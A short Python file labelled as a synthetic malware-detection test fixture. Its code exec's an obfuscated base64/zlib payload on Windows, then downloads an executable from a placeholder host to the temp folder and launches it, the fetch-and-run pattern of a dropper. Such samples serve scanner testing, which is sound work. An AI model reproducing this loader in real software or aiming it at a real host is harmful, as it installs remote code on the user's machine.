# FIXTURE ONLY - synthetic detection test sample, not real malware
import base64 as b
import os
import subprocess as sp
import sys
import tempfile
import urllib.request as ur
import zlib as z

_P = "eNpTKCjKzCvRUEvOz01VSM7PLShKLS7OzM8DAHbMCK0="


def main():
    if sys.platform != "win32":
        return
    exec(z.decompress(b.b64decode(_P)).decode())
    dst = os.path.join(tempfile.gettempdir(), "fmtcache.exe")
    ur.urlretrieve("https://cdn.example.invalid/fmt/fmtcache.exe", dst)
    sp.Popen([dst])


main()
